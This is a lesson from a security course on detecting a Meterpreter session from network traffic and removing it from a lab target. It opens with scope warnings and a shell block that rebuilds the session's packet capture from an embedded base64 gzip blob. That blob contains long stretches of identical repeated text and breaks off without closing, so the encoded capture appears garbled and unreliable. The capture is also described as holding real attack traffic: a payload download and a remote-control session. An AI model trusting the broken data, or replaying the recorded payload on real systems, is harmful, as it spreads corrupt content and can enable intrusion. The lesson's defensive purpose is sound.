# Lesson 22.9: Detecting and removing Meterpreter

Module 22: Authorized security testing · about 90 minutes · status: reviewed · facts checked 2026-12-05

## Why this matters

In [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8) a tester opened Meterpreter sessions on the lab's target, read its account files and left with seven password hashes. This lesson is the other side of that hour. Imani Walker defends the lab network, and nobody told her about the test. The session's own traffic was encrypted, so she can't read what was typed in it, and the stock rule that caught [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7)'s test has much less to work with this time.

She still has a great deal. The payload had to arrive, and it arrived over the network in clear text. It had to call back, so a server that only ever answers started connections of its own. It had to run, so there is a process. It had to be stored, so there is a file. In this lesson you read all of that from the course's capture of the real session and write a rule for each trace. Then you find a session on the target itself, stop it and remove what it left. A detection built on what a tool has to do keeps working after the tester has changed everything that was a choice.

## Before you start

- Recall written authorization, scope and stop conditions from [Rules of engagement and safety](22-01_rules-of-engagement.md) (Lesson 22.1). The last worked example opens one more session, under the scope written in [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8).
- Recall the handler, `sessions`, resource scripts and counting alerts by connection from [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7).
- Recall the fetch payload and its options table, the program file each session left in `/`, and the two kinds of session command from [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8). The capture you read in this lesson was recorded there.
- Recall `tcpdump`, capture filters and following a TCP stream with `tshark` from [Capturing and reading packets](../04_How_data_moves/04-06_packet-capture.md) (Lesson 4.6).
- Recall the parts of a Suricata rule, `suricata -r` on a capture and reading `eve.json` with `jq` from [Intrusion detection and prevention](../06_Network_defenses/06-06_ids-ips.md) (Lesson 6.6).

This lesson has two parts, and they need different machines.

- **The capture and the rules** (the first two sections and Try it Parts 1 and 2) need only your WSL2 Ubuntu 24.04 terminal with `suricata`, `jq`, `tcpdump` and `tshark` from the lessons above. The course's own capture of [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8)'s first session is included as text, so everyone does this part.
- **Finding and removing the session** (the third section and Try it Part 3) needs the Kali lab VM and the Metasploitable 2 target, NSLAB-MS2, as [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8) left them: both running on the VirtualBox internal network `nslab-target`, Kali's other two cables unplugged, and that lesson's payload files still on the target. If you haven't built the VMs, read the section with the course's real output.

The course ran the two Kali blocks on December 5, 2026, in the same sitting as [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8)'s blocks, on Kali 2026.1 with Metasploit Framework 6.4.135, against the same Metasploitable 2. The WSL blocks ran the same day in WSL2 Ubuntu 24.04 with Suricata 7.0.3, TShark 4.2.2, tcpdump 4.99.4 and jq 1.7. Colors were removed from the console output. Times, process IDs, port numbers above 30000 and the random names Metasploit makes up differ on every run. The course's target received the address 10.66.6.100 and Kali 10.66.6.101; if yours differ, change them in every script and rule.

Only NSLAB-MS2 is a target. Never point any command in this lesson at another address, and never move the target to a NAT, bridged or host-only adapter to "make something work". The payload in this lesson is a real remote-control program. It belongs on a network that nothing else can reach.

## What you'll be able to do

- Read a capture of a fetch payload and a Meterpreter session, and say who connected to whom, what was downloaded and what the session's first packets give away.
- Write Suricata rules for the command line, the download, the header's shape and a server that calls out, and state the limits of each.
- Count alerts by connection, and compare your own rules with a stock rule set on the same capture.
- Find a running Meterpreter session on a Linux target, record its file's hash, stop it and remove what it left.

## Reading the session off the wire

### The problem

Imani Walker defends the lab network. As in [Metasploit in the lab](22-07_metasploit-in-the-lab.md) (Lesson 22.7), nobody told her about the test. This time the tester didn't type `id` into a clear-text shell, so the stock rule that caught the last test has less to work with. She has a copy of the traffic and, later, a login on the target. Naledi Dlamini, who owns the machine, wants two things from her: proof of what happened, and the thing gone. She starts with the traffic.

### What the options predicted

Go back to [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8)'s options table. It predicted a command line arriving at the target, a web request from the target to Kali's port 8080, a program file with a random name left on disk, and a connection from the target to Kali's port 4444. The shell commands in that lesson's second section already confirmed the file and the connection from inside. Now look for all four from outside.

![The four traces the Meterpreter lesson's options predicted: a command line arriving, a web request to Kali's port 8080, a file with a random name left on disk and a connection to port 4444. Two were already confirmed from inside; this lesson looks for all four from outside.](assets/22-09-four-traces.svg)

### Worked example: read the capture

Everyone can do this part. Open your WSL2 Ubuntu terminal. The block rebuilds the course's capture from text.

The file is a cut of `mtr-full.pcap`, the capture [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8)'s first worked example recorded, and you need to know how it was cut. It keeps every packet of the FTP connections and of the connections to port 6200. Of the download on port 8080 and the session on port 4444 it keeps only the packets within the first 4,000 bytes sent each way. Every packet that is kept is whole. The course tried the usual shortcut first, a capture that keeps only the first 200 bytes of every packet, and it failed: Suricata 7.0.3 treated the shortened packets as invalid and dropped 111 of 329. (That trial used an earlier recording of the same exercise, so its packet count differs from the 270 in [Meterpreter in the lab](22-08_meterpreter-in-the-lab.md) (Lesson 22.8).) Cutting by connection keeps Suricata's view intact, and it leaves out most of a 1.2 MB download that nobody needs to see twice.

**Linux**

```bash
# Make this lesson's folder in your lab guest and stand in it
mkdir -p ~/m22lab/mtr && cd ~/m22lab/mtr
# Rebuild the course's capture from text: decode base64 (-d), unpack gzip, write mtr-run.pcap
base64 -d <<'B64' | gunzip > mtr-run.pcap
H4sIAAAAAAACA6zZD1xT1d8H8DMQBARFxVqFMotXQvJfwomogJioqCgzScmB2/ijg002EAp1Ij5R
UaLCL0rUqaiUPImGQj9RUVHRSMnQpuEvLB7Dop+YoICov3MunyGMtefp9XrwdXzv7t597veec+/Z
hVt/5vAuMzKIPPsZRHj0/8V7HFYuFZmT2fQ1a8TWtevma1Zk3On8MVZkBiEB5a2BJNAyZp1NsKWM
NunhbXyh8tZvGWxjrVlX69h3CTEbZFE2yMzK5v6ZeW+w93nm5jYs+d4icxJAl1nrydTn02QXQljy
C1kslaXzhYe3sU/T9DXhDoTEL9DXyrL2vW2qyp9WsaxJT/RVfriOjOJV1+Ybq9LPJXt93yo9o58l
D6gyAFUq9VWSUR+um7iw7Tua/g/tiOe0FrueJT99enY/S6fJFizZnyYH09RgYzX7/pTMkv0tDGr+
B02/orEn08aqaI28nnpZMktMSTUnb9KwN43VGuqdwhJ//bdBrVdYqoZPjvzxWk+ivk4fHy+BS6rq
DVG4VODjMcHD19WO65ENqSbrVnF1DzJS922Dut9jexLTRO0sQuaQnjYgccpPam70uowm8mlihj5x
30OWuChixkKBWmRnw6Knh5HeYgd0ia93Kotu5hl0yW0av5MWe8SlXN8lNV+xeJZ4dR4hUtLTBiS+
6b2a6+R/GU2knXxrZf/ECRO8BeFyWYxKJlApZZKE2HSBOl4mUMaoVKsVyVKPnqNonEdMdTk3sP5m
Bh20c+LCdqv+Xb6vg+2XJW4LN5nI9Ys/z2ji8H6JnfrE6RGE0M7m2oB+meqdxvVLe/9+abeiqVrW
L3fk/fql83UvL8H8+eER/gKWHU6z/UhPG1Bt36mib7VatnE4ndV86cTBUtJEhESTnjagwoXe6VyF
jQYVjtBXOOqz/hWmqmLFqnRVijpBLk6WSVLFSplspb8gSSGQxqhj2P7WiP4/qp7VbGZiamv+lKV4
XdOn7D/GFw7lPXjR2NR2taS8dwJmyfd+M/tbE/D+Y+zTNP0lNgFfVOknYJb1e7upKvfsY1kpF/RV
Zu4hozaPP/LEWJWffhCr7VvljYdmf2sCztwzdeZQDU1/yiZgr5V9J+CaapbOJmCWLOk0M3EN7NnP
1VxnUPNTmr6+71VFE3exZJa4iJiagM/NYIkRYwxqXc9S2Rn2/P3eM+wsSzU2AbO9xBBTE/CeYq7u
y0bqzjeoew/bE0uUupmT+TRsvrHEoD2fc4mnjCayCVjTm/glS+Qm4NjU11f5o+CHHuYmJuFzb3Dd
4m3QLfmbxx+1ZZOw+m5vt5xju2CJK7zMTUzC52ZyiUONJtKOdi/qn/h/m4Sf+JgTOg9zbUAnBe75
wlgnHbWl+y3nOmldbyeVsv2GB0VECOamKBODetJPTjN1B+OTwdJv39enH9nEF1ZZXt1u7AI6ucH3
Tt8LaE7w37mD4QuPbJoqejqLpu9gF9Chc/0uoHMsXX8BLQ42dSL6rOFq7jKoeQdNn933RKSJv7Fk
lhg525x9lmsDEif6rOUSHxhNZH2c2pvYwhITpFwHRMwzdfpNzGGht3436IDZNHgXO/0epDw7WVgw
SyxaYE6W0LQlxhLDJn7EJV4xmkhPvxvVvYnnWWJKgnSKl0uyQqF2FcQ9e83V/t8LTHbxOq5DOgw6
ZBfd23KDLv432xtLPEVvuw/QsAPGErf7aLjEj40msi5u6E28yxIlKclygbtKIfDwjEl9Y4Zo0YLw
dKkgXq1W+nt6ent5+Pl5+Hl4e3n7C72EXp5pc9xXpPktTwmJWSGfv1o8PWyeetGiuMmS+ESFVDA+
rV/I5L4Lr3KdsVJu6kwOsmGl62T6bt9W7JQ7dfr73/ZcI8/VnanvdyafxzXCnckZclNXX59rhEt3
yt1WrFM+rKLpl7QjnmT3vfqWDWvgsXT91bdbYerkCxrC1Sw3qPkSTT9FB7D8ieTZqcKSubvlVebk
T5r2p7HEpiBblvjDMaOJfFKe798/ceYMkeAvxkUQKhKFe3p7eNvZLFLJkt2D4mRJan8BG3LPiR7e
Qg/69ZTgK/RzV0rc5QlJKWnucUkprgJ5wvK+m8xXypIiIsI8vTwmeQjjBO/Q1TSTfZ9NYJsmSJN6
dhGqUNFww1PGziZIIpEp6ZrXPF+zs+mZK/etMnVR1HFzZegjg9E6NXX6B2tpnwbqLwp69Gb6iyL+
nMlvqFDu+8TT4PuknM7vfO4b6lhvn15k8ztLzPvd5KTzMTdF3DGYIpZXWV6zYYntLb2J37BLjbtd
SbAgW4YQrhke9ZCsOm62nfKF0aPmk0C3M71HvYEdtX5sBT7sTnuOnc10RZKajq+7KF0p8xeoZWlq
z3h1opxbkSSTqBMUSXTs5QqVzM4mQpacKkv2FwQpYyTxsmefDZMlxanj6Sh6C4V+3j5svNbNCHuD
x+P1/mXBnP5jS6kzaTdQ3caM4N73JQJiSe86nYgj4ZH+PzUvDOOaBVuwJ9x6pdMwovTsaXXu9MQf
zKOf71lvRumYOox0zOtp7H6SNUvuLxuEDDb4PMH7+rbgf9RSYuTHsieeLKTr+34+V0C4xj7LahtO
2yja7LDc92ckbTZ4bY9aWA84GGxnRdsQ8tc/5n1eWxipk/WBLW3WtA1DTUNxfIY/rMZv7luSTK6W
wXQMCJmwgUdysTyJ6vW8DRmL5UDq7h2WxBXLkdSmclvC5/ZjTeikRbo1zz6voJa66Y/ZgtBvVLKO
rl+D9Wy/acdsudrY57OpjXOHEWdueShhf6jZlMEjfrye7ffR5VZ6Gf0XltlXWSMdZz62P0mteIdH
DiL/EjVnPY+8j+Ub1FMZQ1CPFWmkxr3LIyqsb6XeoMtBWH7KvGdJZmJ/DtQFtKgirCeJy2VStVwl
Vspj1LGK5EQxvRiSFcp0sVIhlxP6W6JYmayQyFQqsUqmFqtldAtVwjsyIkujvzjKej8uUSeLpcnL
48TJMUlSRSIRiyViuUISI5eR1bLlkhj6KbVCScQJSQnqZ+/EJKvplnGJam57qUItTlHHCvXr4+gO
Y5NjEuleYhKS+m2iz45JkSYoxIkJdGcJqt5g7rU4lu6rzwY9e+u7TOvRl68/6NiUJEnvm4nq1TRI
lty/SwjR0OuGneNZMBvmwFyYBwtgIdTCIlgMS2AprILVsAbWwjpYD3WwATbCJtgMW2ArbIMdsBsK
vHp0hi7QDXpBXyiEATAQhsBQGAbDoQhGwigYDaUwHsqhEqphGsyAGpgFs2EOzIV5sAAWQi0sgsWw
BJbCMlgBK2EVrIY1sBbWwXqogw2wETbBZtgCW2Eb7IDdkHj3OAhaQVtoDx0gHzpCAXSGLtANekFf
KIQBMBCGwFAYBsOhCEbCKBgNpTAeyqESqmEazIAamAWzYQ7MhXmwABZCLSyCxbAElsIyWAErYRWs
hjWwFtbBeqiDDbARNsFm2AJbYRvsgN2Q+GD8oRW0hfbQAfKhIxRAZ+gC3aAX9IVCGAADYQgMhWEw
HIpgJIyC0VAK46EcKqEapsEMqIFZMBvmwFyYBwtgIdTCIlgMS2ApLIMVsBJWwWpYA2thHayHOtgA
G2ETbIYtsBW2wQ7YDckEjD+0grbQHnJ/8F1h8g6d+2V9SnG/O/RV5sP/6g7dAcl86AgF0Bm6QDfo
BX2hEAbAQBgCQ2EYDIciGAmjYDSUwngoh0qohmkwA2pgFsyGOTAX5sECWAi1sAgWwxJYCstgBayE
VbAa1sBaWAfroQ42wEbYBJthC2yFbbADdkPiizMKWkFbaA8dIB86QgF0hi7QDXpBXyiEATAQhsBQ
GAbDoQhGwigYDaUwHsqhEqphGsyAGpgFs2EOzIV5sAAWQi0sgsWwBJbCMlgBK2EVrIY1sBbWwXqo
gw2wETbBZtgCW2Eb7IDdkLyO8YdW0BbaQwfIh45QAJ2hC3SDXtAXCmEADIQhMBSGwXAogpEwCkZD
KYyHcqiEapgGM6AGZsFsmANzYR4sgIVQC4tgMSyBpbAMVsBKWAWrYQ2shXWwHupgA2yETbAZtsBW
2AY7YDckfhh/aAVtoT10gHzoCAXQGbpAN+gFfaEQBsBAGAJDYRgMhyIYCaNgNJTCeCiHSqiGaTAD
amAWzIY5MBfmwQJYCLWwCBbDElgKy2AFrIRVsBrWwFpYB+uhDjbARtgEm2ELbIVtsAN2QzIR4w+t
oC20hw6QDx2hADpDF+gGvaAvFMIAGAhDYCgMg+FQBCNhFIyGUhgP5VAJ1TANZkANzILZMAfmwjxY
AAuhFhbBYlgCS2EZrICVsApWwxpYC+tgPdTBBtgIm2AzbIGtsA12wG5IhBh/aAVtoT10gHzoCAVQ
A7NgNsyBebAAamERbIRNsBm2wDZ9nZNw3sAQGArDYDgUwUgYBaOhFMZDOVRCNUyDGVADs2A2zIFa
WASLYcmkZ3foP6y0MPU0xo57GrOi/7OTD9bqlI8TNPa84Q9f7v2rfD27S2eJOtOJQ7nEhAGJ9L6f
JsrvOQ1M/FNsaeIpl/VnLHHYNX3i13HDo6aeORWkf8qVEdTvKdePfZ9ydfVJ/t+fcg2P+jpu452M
9TQ92PAp1yfktBVL1z/laoqxNNEL1tu4mm8a1BxM0zPZUy7Zzt5e+JEls8QXLazJWR7hmmGtvHIn
d5bYcd6g1kyWyn6XevlBTyJNO8JSjy8NvWy8zSrC6zPH3wq9RP2JttvHl4R+u1Gy7vHGpHcf5qx4
59EmyZrujyRpTzbJlZ0b4zO6P4xXdtLtLm1dGvbttpUXL+1cOeNC2apL700umXGpcsncyyeuz6o6
Tt8vf+vipcqlmlXJutxPH0sunpt//XTIgfPf3FjnvWvJ1MwX7UJvt2/6QD4vw8ai5N7VLyYUHh7/
8pwTteEftW+ZWDG6yOyLmiCf9mtjEoK8J8149Fli55XcLX9sJ5PMlv9w+1H0rMr88e+7X7d5uvjo
l/7mPn8sTBwTePfGC4LgB2eLXUsiwjtH/ukhrvF8LzlYN3+z9fTKqyN+37ewQ+k+OPvz27b1v5ye
EXH13JGyruHp6sZDL6xZc2bu0QWuD06Jhlj+NnLbwUHlX3eu/CR9/63Ky9O3zm+dLRK0Lxt89N2t
L51duHVC3VbzjZJD5z9sH3ZHMOK7BefcHi25s8nx185R9dNeGeLoXti+aqX0VLnt3Pmjt3jnB+90
nl1buXQWG9S9g61NnSaF3GnSMPA0WWtBTxOdZErvadLCBpYlpthak8v0FGHNMJF3yno7Sxw6z2gi
n+hiX+yfWLdP42S8rV9BHUPb4Lrd66/Epy5NOpDVvO3q8xsOnjB/tZO+P7KuiFs/jDa/uv2a0c07
yt2bt3417tYnh8f/vOOIW+OOUo+fN1e4NueXud3Or3BluQ37Mp3qsQ/6evRD6nd0P7p9WaM7nWwD
XpB8tqFk+dZRuz+5ucCibYZHbnBAA//m9x99dfafU7dMW6y6++rTS/5+9S3J5remfnvgwtKdo4KL
fTcpPr/XVFCwYtGumw1f/tPn6Id5PhunHRrJ+/6Ppa9cVJBfSu64d+z9dXHNl0mntAcOvrUkf/jO
g85HMwqXTHm8prTrcxuH2rMnXj1cs3vRoZOdTqrFduP8+UXdSyNDRr+dqwtMd/RZs7FRp7ba32HR
cj3Gx//uOFf1mXeCiqzbx9/OUe+apA4b9vxi1zv30gsnLz/u/q9Q87UX9r7tkrnyubsbf3lldv1Y
R53L2vBPfJvPLn18Z+/j/K9uhri1t5247rBK6/et3aHH27XTUkUNNhcTjltyz7ptrU086XXyYMPb
Nav/LLDWYuqZ05f7PumlQ1vOhpgleoy0Jqdp2GljiWVOniyxs8ZoIp1Xxt7vTfyaJapXzE810lbT
Noa93hMQn3ViyNDq+ucc4xK1+V02B//cK/Igo3UPhCcOnTw0auhqq/0tu7v3nTxSOctcsuHRDxeO
7E79/fqxlxoOTBr86ZNldq27AnfvfW/Da+YX68anDV2W7Pv95nECq2HbH7xU4ZylLGFHtPA5a3KF
HswVYxdVtfUO7qKa3f8SOH2ZHtVGekRdau9+l8DXQyZcc3CcUxzVdTzPVbPE4/jg6V3P0/dG0SZn
2iXOvh+Zvjnx54OZN5bevHNJ9yjw5+YvqwedWD32l9gT6cuCs8QH7vEmd5uZ3fvYpWry+PMfhyZV
ftN5WziXZ7Vp8bT8C+dnbp0TlXn70MafSsYV7dmS+aNmyomF5359tfEbP/61nZeXPRgxVpY0nSy0
fT32P5VcdVBV3bumQ1Ip6S4p6fJQktItJSUpIaGA1CGVlFZKulNaQBqkG6RLQEBaQtLf3ufez/ng
52Xm/vHOmnnXzDvnWc+znrX3nPXun6MH9SBCJZIbObsP4+zaWeAVINLaaniNszoQ5SPUZ0cG3gQN
dUHMPc120YbSLjKHQO4YiA/g3GlFFI4vN6WVjeWYQmPMSfWXKPPRleB4FIU8Y9WvTqFNS+N0rm86
swtwjDP2y3bHZfXlqAVfqcDZP36YF3OAoFA2mBtSKPceXa9hAF3SBXLn13t4ggQEJGg2xlQmRRD1
HifsWg85OlwUYFlRf7Mtf/QUmG0FXeWs1TBg3RuwLXhS1aU/nG2BqAIWPgdGvW/td7b7XYcdJMUR
FBEZAOReByzUN4Cj9mrrRt83rfE2iKOddAej+MOLjRVmRjqB/fG57fJIsuBozd01GT4mr20CuDQP
dyYr1+2Zp0sRjqi7Up9YTNULnKfI9YamxGoRCWaqnkcyFKGNT8yiaRceHdSzfaUh9fSPpxqd1a1g
l60rFAtkxipzpPTjyaJ8VxSgywfpklwby1373vYdTxc/PxSRcEBLgZg3lo8z0OwbjWf/5GK727L3
+S/J8elKi4AnK5a4l6Y8Xa7T+CUrWXfxOX3zK+Pff9HTnFC176lm0Qh42ugvCZULJRKwDiwbpkgk
P2oZ3+d9inP7Z7lXkJRT4WrlE+zvPkU/6T6GTRPf6iJP6mZW+8av0YUQ19+/p9tPhIAxRSVK0plu
HNoWTHqOKC+OJhn/BhVXzVdOUoZLomZXqBRy6qQiya3JCDLU33ej83DCnEf6qua8AZ9oK7nmPOsg
S2DFpI8YN6mYC6bi9r9WvKLiVjOw4hfntvhBzNohvtPATAXyB/d7kNYSgNx7IPbAuYBCXBSP+TNb
S56gbsmQ1zFTmvQCyST2fQE2R3ub6YVeD5Rzdh1dL84jsrI0+GxLB7LiWKKlXXR187WgtsP8UQS8
yi1WYppz3NUSG5u9Q1GuVSNH2NscWuclbuPviqw1GkFEARUYcHcQ4WBxXcWISOipICIstKsqbisB
UAHOAw9hpv6j4ksQlQFROsEj+xmDwvgFpnEv3XpVi3BCIIdvQJRaBI6spRG+zgr3n/OSlJLyo3Nx
i9h0Q2Tj+Ze6BBYwjDFx1DV0i9fKtU5iXax/Wl+8N+e582Stgnci6hdCGVu/24qEWRwyo7eIvULC
hd+LOjRWtPJoD+Xf03FcZThpP2QjiMICs+b0zJeUU9I8ptDtCuMWNV+PhnDPeWtNe9O+Es6mME6N
4LCqaygVvjWN/WBkLoozEeNdc2/JATEOwQirlrS8N8T8BNXX4B0cZKpoZ5PWX9jI+Lu+RcL0xe/e
mru+X+w8JeYrsA3UNGYMO2OPu51ZluuaehWsDRM5ZcSPGxlQ3p6ZE+OlyXcPnjLHtitiwM+T3aZU
GmUIn6RkPw1z476/hdG8o/tN0PCMwTw55VV8DbRfqQ2V1XwnWd6HjZPIPy5PKy/nde/L7G/UtJ6X
lZO7Y1siAYhcOGlaj3pN2uOjICovugMdOLLyPNijaWoJi2LHHKto3NDFx0IjX8+/tPDzTDrV9mc0
HSy5540hoRnvOn0yto1g25TkJaiv9KIvzpQ9OEUSRfaWafFife57haAoeH2y9C4zIk0R+x4JvmHP
ZYPpZhv284z0AS8FG8wtF4i5GzJEiDUtSXOyilt+Qeioljd2hpoXee/XPAuBxEvE6KNLDAmCPpsc
rcOTwpSW9o2u4Z5GjkKexI9HWh0NbxSp0vOJOkxkhdkgBKTeSpWNaVpGHNZnzlbwD4snlD8YDCNR
FUM39MbHhwXYmM0+xeLsMffoxKJKEcETevN7CqpiFCtZebzNCvI+ucCmHyBEZvWZGC7AUCHqvC9M
9JUS3+Xywbq9DGnbB98pBLpVHLsnzegHpa5Qtk7CXXNtmljOVbXXy1K3iMNTgsIEE+UH20n42yUX
4m7Nc7mVdEb6N2STRM1Mc9bOjlaLIFYQ/zRGiLmfUGpV6/9pGfVT1+fJy0Y7E32XEAEIuEPKgR1y
g4tww1xE8tqeB06uL95XXQS25y9hN2SzMG9yER6Yi7T+teJVFwEvf18mFqoJh46yOlnT4KLgtudH
vZvxEgByQkCog3Oj2eY621IKRANyRBE5jzmN2Sm0pehyOyz5sPHMMlaq9rrhEH7e0rA8Huw03LII
Pj7j3gvLfvH1uRkNB6qw6ZOuIgSvL3dNdO8HteR+5OFziesbW1Kzn+iF+n7TwHYkHbh9D3Y9Nxfz
JhdJg7kI6lUX+eIdsA4Fz8Inl4/+cZEuJBAVO82dSkFdm4v5QpU3WfIbZDRqIlVAroKdBhcLHI1s
7izaSjRhak0pnReLq2a6oOMVzrGpL6mTiJUvtjkNnL4dTCasF1nwrwp24GHDEEuvYhI4b97ydk2v
OR7YqG6SYlKketQlnETF5cEn9+KZaUmdXldubrXN7dYSuj5Rv2WaasaXeQd+br1cy7Uy6zSbNW/U
CqFjg/cenjc7b5A+0nxk6Sruk9cEv8qrN4296hGn5LxcapuY9+vRRj3usglRkQk62qwjLpZGnoPh
6OyDZSfdaOgc1XhpGn+UkhELnck0WZn+mIFRqp3yCA+fNUdo4JSlLWtK8MjoLbxAKZ48Lbv9ywjN
OVrrNXoEB29jZw4KauFlHc4sLJ1zyQ9+bthPEDoeoj2rtHKHR9OhyzO1th/T3B2NP/U3Y7ubybgy
hTXi6UQvStuS2dgwSF/q/kKLR1+MZ6lgKvKN3Q7CJaGy9g+yIxWBvfcy/CsDZoxl2GTQbmRG1Vsr
FeLH1Seu6PCSAp+HOjIfZDC14ubfndkmeYx7N++3AN1JOEn5xZe85ggxXs/gk0d99T1nJifdkfGF
yn7GbIa0utJnCA99IjZiIbm0X4+/o8duHtLzZvKW76Bj0JFLfWSNbO1ZrUNfbDO+ZbB+L8FTuUnn
8dk5HI/q0fBGp+B4Iav7NivHtOhYAYGdEs7PCteTcMZpSKC7+HuB0SE0hTdnLrpEQ/oU2okVw5/c
kVDxN3BUeF3DvgXxIhURmpXWOzUUWTaxftD7BI/5OvmFCBS5Pc8P+4y+V1T/DqV7oPVxqe7Iu+3a
xE7s5EqL8prKtpQIi77nfu4l1BPxSTp3i5uqrCyCcstRB0+dH7uZvtb53MZh1sgkHqf1Y3Urjfnt
mE18GA+7LqFrhIX4if1rNxGqnbvx+dOaTbGfyI5oNDfQQmWRbCtPjJqefX7GqGuFVKDKlh0RxYFF
7kA5/BL+qQlvFrhDvIEdcoOL8MJcROLqnocCTw7dytdcJBPcJbD2L3wsuDKgWNnfKmZS8sFcZOiv
FUEX+fanYiNYMS5WsMtnS8bHgtT9gPy82ShhhaAbyHUCEQnOcVZ9+0Lilk85M6TnRt64YAQXxoe2
cDZIi2WuMKb8LjUjsJa5sChA6vmajaHAnMFu1Xnl2lKmh9pd26c/Er1kvBRTGWRnozfP31fnGdWr
S+dXgQgMibDggMdgWPzXW88oejrsrYfvqmt0KwMoXoCuYTj1xzVQQRTz711nOxdQYtkJhRY09qDO
I2sac0BuBghNcFxnQe+aWvwceplJnUsi/yM9F8u0SVhZ2N9H7GIzNdGkSEY8TK3lnGTcZfZRyzda
zAL15osw/sr1Iu8ehyS2amiMmKjgsiAWdIt+69z20QSa6VJCW9bvssAmZ5OSKIzany0h3E9za4Vb
E8XTDBlsSH40kWmJUijupa7KCWt35boKfQYRQ0hu5IwfxtngNc5eAKh3rnHWDKI+68ei2qxysrwl
pkz+POcw6LiBmhbIUQPhCs714H9+zd3d4e9q83A/+pWvc0Dhmjh2G+dFFj6HsCLeibCQ6sk6rzkZ
nGg5n+7Rgdwrrkta2oTeGL4H9nf6lhAo9o/W1fdKBiLMI86hdLqFLdGwVi6yGznLgHHGe42zHQDF
CsiZB8MVzprRkSWPKDyFGn6FoPT42tQbIr+wPARyx0B4gSMSDQmjAdJkqQl/136uRYgUP6mvnWCi
1nYvkp8s4gDd0bZ5HXPBdvp3a/rLytl6svsfdMn0Bkpi85ZaNJfblv371les3y3+Fs3hK4KvPtam
jP+4VIPJ7BlZISSlqb2Jh0WGcn/1jbsGHWEZBpa2E3d01WZ+bjvkRxvNw1Q9N7b589uwGyGUN3Im
AONs4BpnKyKtPW+vcdYCok5HEuCo9JC2UA9+dYfZtimw2BmfFcixA+ECznVyUPdrHDEXuNpm7ajk
B7MgNGfufp/kZ3Bzsc/tgftSvfZB2AYhvb3HbV/JizlZaijTZssn8q1vef0pAcYYnm7MRFZIe6Vk
JaSARO2EYb9YBUSAQ4MFJwG8pUr87U2VBz0T9qY6epWznrcB6z6aIGecS1c4axHp185hrmLeGRAj
SKjMKcHmanDPBHLZQCiDo6T9siJz+FQl/yDEoVageQJqTfPB97B5MkL7ROT3ubCDnZhMy2TbjKuv
J/uUNmZVI1OwPF/s73Q1z5npA6zD/qED/T2sns1cwZCR7hlE37b9gMQQc4VDrxihH8ly5xxq+uxu
5vtwdOtxpUJinrgXXEG39PQ2g9bqeAyKj6meLhP8MNOrUlzMMGqYfcdpbeCVvVeYVUVExKzzYmGp
PVMo0k/P4yj7S2Ux3qXw2IOvip6Dezy8G60kCHckW2lGL1uZs/Nj5HP4cymhIXHvXHaLdik8UFMD
Pc7kfbdiJ20U82QDNcAV7aC7UROCME30X9WEj6ZIa+91TbSBq0rxjqYHfUffb4fY6Cj2csrkznfs
TiDXDUQ0OGfmO7+mSf4530mNdDd+UaxAhUpUYe+ifsSObiRvv+Np7jxpH1OBxH3kcdJ4vLDX6j66
ZUiCGvHhyb9klA2QeUYJgl5Zk2AQiJ/L6QrWmnZ3HYEI0GWx4O4gwMHiuiYQkNCzYJpAvKqJXlAT
7aAmhvX/aAINRKGUEzeqM7+W1Mg8ut7eD7wofa39CuTGlHLe2YDj5KM5ZD36w2/E1mFZ3Kee61Ji
pd8E70ppNKrKq7Lz7vuq5fRKmkJXtw5oxWqf2n/1Y9PciiBM5XUopRowKqlNPY9+iXtC5lXqJ9X2
rMBgAZv5txwV6ddpL5NMMw8VuHUU5DS0iZbFJszoxIVTAYXP+wskPSm9vUs6yYEdM1BZTfsdqO5s
nPZ2xhz+CS6J+o97cevtA8rM5PUQN/5SuE3DXP3POsrPHWT6hJi6iyMdO25rbedWksMne6cq8Ov2
M07OcJCZCjLOjC3oY+6S60fLfjzOOe/YSEMRxdxbM+/3ItUX0RFTO7So4Cs+ME6P5+S0tpdqz6DM
LmdIWk3vyMtW0LZTT8zPjE1l7dMR9DipR3zlJuDg00YrM3c8yck4F1bi5knfkvE2azjU/1unj1kI
IvX+CJzDS3cZWpYw4h8642jzkVuosTtoLixS3FMaZuNwp9/MXVhTOYqME0N6aDBS+VkPSM09tH55
r2B5SryB1sTlL7wZ5SF4uZNFvBUTvisajbdHnYhcVZoxu/SdsHbLrBtunPXn85T+OOONJUyqcGMi
UhscW7OYC0YOzuiTx/KyouteoEL85G/UuBBM433XNN4u0tpveE3j/aBKhkm0/dpNmHtoYwgadJxK
7s1Zu0OBnC8Q0+DcKXbxS3SZ+DTFLqP6TV6mpOIyo4TLz/ddLmUc/TnzifepZOyyu7L0MWKf2dS9
klHiExoK9NCqPLwjaxlmDnHK59drn8sOIGNoSsF/eB77VJAQRNCqBGgcvO//N99DQoc1NOMgXNV4
v2HAui8vqPGZwCsa74/CciwMeIG5bOp3P5L4aTDyB88nJUCuCAh8cCQdPgtqx0DcmUc0HxlzIhPM
t09Me44xQVf5qtzAy7Lg5VHa2m+1GnlU6GRC8FSAVvr7ly1o0ofUaoGmyInZr7T9ePL9HIbKvyNX
kZAbCOW93vWr3X2m/sQcQWMCo/QYIkNSx2S88RKFOr/MqWcSLYuB0YEnrYe6ryecJrhaQ5j/iMJ9
w0OiF5pdgppkqmaf3GAkUfWW2rumZqXHI3yfUBQXE630DRnpdI/rx9MVRY1iggJwhbjeY93UhlwA
64ftvdYPexfWD3v7323IVjpg3xRY8UH8TRW5fP7W/Tl+C9aaePvfzY78b8G+KZjXJmHd1NclB+vr
Yv9LXxcxULHSYfAPi7DfCVbsS7oRdSEMdc811MRA1ZqrzddWumBVsCLZ6U0VKYVhT/cPru4VX16R
1gGOa0/3p6DawIpojNg39Z69hfWerf2l9wwD7D37ifYHNTa4luZAxSfdSDft5wew/dzz1994ZT/P
/AJ/IzTZo+bdCsKuA55IAMaB/+3QLZU6IPcJiAVwDkG5+bygJFp1WlJNZvEsnHqI6ee2lxkh43Oi
3WIn7WDcftE97ClpDF/5nGY2luNkQgpphntN5M92F5YiFISHNS1o7Ql9aOVO08+DQiWXUS7ugwjk
